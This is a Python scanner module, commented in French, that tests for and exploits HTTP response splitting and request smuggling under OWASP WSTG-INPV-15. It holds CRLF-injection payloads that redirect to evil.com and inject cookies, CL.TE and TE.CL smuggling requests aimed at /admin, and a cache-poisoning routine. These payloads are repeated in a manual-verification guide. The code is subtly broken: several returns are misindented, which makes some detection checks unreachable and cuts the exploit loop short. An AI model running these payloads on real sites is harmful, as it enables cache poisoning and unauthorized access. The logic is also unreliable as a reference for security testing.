# modules/inpv/inpv_15.py
"""
WSTG-INPV-15: Testing for HTTP Splitting/Smuggling
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_15(BaseModule):
    """
    Module de test pour HTTP Splitting et HTTP Smuggling
    Détecte les vulnérabilités dans le parsing des requêtes HTTP
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "HTTP Splitting/Smuggling"
        self.wstg_id = "WSTG-INPV-15"
        self.description = "Test for HTTP response splitting and request smuggling vulnerabilities"

        # Payloads
        self.payloads = load_payloads('http_splitting.txt')

        # Caractères CRLF
        self.CRLF = '\r\n'
        self.CRLF_ENCODED = '%0d%0a'

        # En-têtes à tester
        self.test_headers = [
        'Location', 'Set-Cookie', 'Refresh', 'Content-Disposition'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des HTTP Splitting/Smuggling
        """
        self.logger.info(f" Scan HTTP Splitting/Smuggling sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester le HTTP Splitting
            for point in entry_points:
                await self._test_http_splitting(point)

                # 3. Tester le HTTP Smuggling
                await self._test_http_smuggling()

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Empoisonnement de cache et contournement
        """
        self.logger.info(f" Exploitation HTTP Splitting sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter un empoisonnement de cache
            poisoned = await self._attempt_cache_poisoning(vuln)

            if poisoned:
                vuln.confirmed = True
                vuln.severity = Severity.HIGH
                vuln.cvss = 8.5
                vuln.cache_poisoned = True
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée (redirections, cookies, etc.)
        """
        entry_points = []

        try:
            response, status, headers = await self.http.get(self.target)

            # Chercher les paramètres de redirection
            if '?' in self.target:
                base, query = self.target.split('?', 1)
                params = query.split('&')

                redirect_params = ['redirect', 'url', 'next', 'return', 'goto']

                for param in params:
                    if '=' in param:
                        name, value = param.split('=', 1)
                        if name in redirect_params:
                            entry_points.append({
                            'url': base,
                            'method': 'GET',
                            'parameter': name,
                            'original_value': value,
                            'type': 'redirect'
                            })

                            # Chercher les points où on peut définir des cookies
                            if 'set-cookie' in headers:
                                entry_points.append({
                                'url': self.target,
                                'method': 'GET',
                                'type': 'cookie',
                                'headers': headers
                                })

        except Exception as e:
            self.logger.debug(f"Erreur recherche points: {e}")

            return entry_points

        return entry_points
    async def _test_http_splitting(self, point: Dict):
        """
        Teste le HTTP Response Splitting
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        # Payloads CRLF
        crlf_payloads = [
        f"test{self.CRLF_ENCODED}Location: http://evil.com",
        f"test{self.CRLF_ENCODED}Set-Cookie: session=injected",
        f"test{self.CRLF_ENCODED}Refresh: 0;url=http://evil.com",
        f"test{self.CRLF_ENCODED}Content-Length: 0{self.CRLF_ENCODED}{self.CRLF_ENCODED}HTTP/1.1 200 OK{self.CRLF_ENCODED}Content-Length: 20{self.CRLF_ENCODED}{self.CRLF_ENCODED}<html>injected</html>"
        ]

        for payload in crlf_payloads:
            try:
                test_url = f"{url}?{param}={payload}"

                # Observer les en-têtes de réponse
                response, status, headers = await self.http.get(test_url)

                # Vérifier si des en-têtes ont été injectés
                if self._is_splitting_detected(headers, response):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="HTTP Response Splitting",
                    description=f"Parameter '{param}' allows CRLF injection",
                    severity=Severity.HIGH,
                    cvss=8.0,
                    url=url,
                    parameter=param,
                    method=method,
                    payload=payload,
                    evidence=f"Injected header detected",
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/HTTP_Response_Splitting",
                    "https://portswigger.net/web-security/response-splitting"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    async def _test_http_smuggling(self):
        """
        Teste le HTTP Request Smuggling
        """
        # Tests CL.TE (Content-Length vs Transfer-Encoding)
        cl_te_payload = """POST / HTTP/1.1
        Host: {target}
        Content-Length: 13
        Transfer-Encoding: chunked

        0

        GET /admin HTTP/1.1
        Host: {target}

        """

        # Tests TE.CL
        te_cl_payload = """POST / HTTP/1.1
        Host: {target}
        Transfer-Encoding: chunked
        Content-Length: 4

        30
        GET /admin HTTP/1.1
        Host: {target}

        0

        """

        payloads = [cl_te_payload, te_cl_payload]

        for i, payload in enumerate(payloads):
            try:
                # Envoyer la requête malformée
                response, status, headers = await self.http.post(
                self.target,
                data=payload.format(target=self.target)
                )

                # Vérifier si on a accès à une ressource protégée
                if status == 200 and 'admin' in response.lower():
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="HTTP Request Smuggling",
                    description="Server vulnerable to request smuggling",
                    severity=Severity.HIGH,
                    cvss=8.5,
                    url=self.target,
                    payload_type="CL.TE" if i == 0 else "TE.CL",
                    evidence=f"Access to admin page via smuggling",
                    solution=self._get_solution()
                    )
                    self.vulnerabilities.append(vuln)

            except Exception as e:
                continue

    def _is_splitting_detected(self, headers: Dict, response: str) -> bool:
        """
        Vérifie si un splitting a été détecté
        """
        # Vérifier les en-têtes suspects
        suspicious_headers = ['location', 'set-cookie', 'refresh']

        for header, value in headers.items():
            header_lower = header.lower()
            if header_lower in suspicious_headers:
                if 'evil.com' in value or 'injected' in value:
                    return True

                    # Vérifier le corps de la réponse
                    if '<html>injected</html>' in response:
                        return True

                        return False

    async def _attempt_cache_poisoning(self, vuln: Vulnerability) -> bool:
        """
        Tente un empoisonnement de cache
        """
        url = vuln.url
        param = vuln.parameter

        # Payload pour empoisonner le cache
        poison_payload = f"test{self.CRLF_ENCODED}X-Cache-Poison: injected"

        try:
            # Première requête pour injecter
            test_url = f"{url}?{param}={poison_payload}"
            response1, status1, headers1 = await self.http.get(test_url)

            # Deuxième requête pour voir si le cache est empoisonné
            response2, status2, headers2 = await self.http.get(url)

            if 'X-Cache-Poison' in headers2:
                return True

        except Exception as e:
            pass

        return False

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle HTTP Splitting/Smuggling",
        'steps': [
        "1. HTTP Splitting: testez des paramètres avec %0d%0a",
        " Ex: /page?redirect=%0d%0aLocation: http://evil.com",
        "2. Observez les en-têtes de réponse",
        "3. Si de nouveaux en-têtes apparaissent, vulnérabilité confirmée",
        "4. HTTP Smuggling: utilisez Burp Suite",
        "5. Envoyez des requêtes avec Content-Length et Transfer-Encoding contradictoires"
        ],
        'splitting_payloads': """
        # Injection d'en-tête
        %0d%0aLocation: http://evil.com
        %0d%0aSet-Cookie: session=injected
        %0d%0aRefresh: 0;url=http://evil.com

        # Double réponse
        %0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Length: 20%0d%0a%0d%0a<html>injected</html>
        """,
        'smuggling_payloads': """
        # CL.TE (Content-Length prime)
        POST / HTTP/1.1
        Host: target
        Content-Length: 13
        Transfer-Encoding: chunked

        0

        GET /admin HTTP/1.1
        Host: target


        # TE.CL (Transfer-Encoding prime)
        POST / HTTP/1.1
        Host: target
        Transfer-Encoding: chunked
        Content-Length: 4

        30
        GET /admin HTTP/1.1
        Host: target

        0

        """,
        'risk': "Empoisonnement de cache, vol de session, contournement de sécurité",
        'impact': "Redirection vers sites malveillants, vol de cookies, accès non autorisé"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger HTTP Splitting/Smuggling:

        1. HTTP Splitting:
        - Valider et encoder les entrées utilisateur
        - Supprimer les caractères CR/LF des entrées
        - Utiliser des fonctions d'encodage URL

        2. HTTP Smuggling:
        - Rejeter les requêtes avec en-têtes contradictoires
        - Normaliser les requêtes avant traitement
        - Utiliser un serveur web à jour
        - Configurer correctement les proxies

        3. Headers:
        - Valider tous les en-têtes qui utilisent des entrées utilisateur
        - Échapper les retours chariot dans les cookies

        4. Cache:
        - Configurer le cache pour ne pas stocker les réponses dynamiques
        - Utiliser Vary: * pour les réponses sensibles

        5. WAF/Règles:
        - Bloquer les patterns avec %0d%0a
        - Détecter les en-têtes contradictoires
        """
